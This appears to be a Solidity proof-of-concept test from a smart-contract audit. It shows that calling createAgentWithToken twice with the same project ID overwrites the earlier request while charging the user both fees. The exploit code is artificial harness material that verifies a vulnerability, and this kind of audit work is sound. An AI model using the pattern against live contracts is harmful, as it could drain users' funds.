// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L02_r1 is ExhibitHarness {
    address internal user = address(0xBEEF);
    bytes32 internal pid = bytes32(uint256(0x1234));
    string internal proposal = "eyJ0eXBlIjoiREEifQ==";
    string internal url1 = "https://server1.example";
    string internal url2 = "https://server2.example";

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _setup();

        _victim(user);
        _attacker(user);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        vm.startPrank(user);
        bytes32 req1 = blueprint.createAgentWithToken(pid, proposal, address(0), url1, address(mockToken));
        bool ok2;
        bytes32 req2;
        try blueprint.createAgentWithToken(pid, proposal, address(0), url2, address(mockToken)) returns (bytes32 r) {
            ok2 = true;
            req2 = r;
        } catch {
            ok2 = false;
        }
        vm.stopPrank();

        assertTrue(ok2, "second createAgentWithToken reverted: duplicate projectId blocked");
        assertEq(req1, req2, "requestIDs differ; no overwrite");
        assertEq(mockToken.balanceOf(user), 800e18, "user did not pay both fees");
    }
}
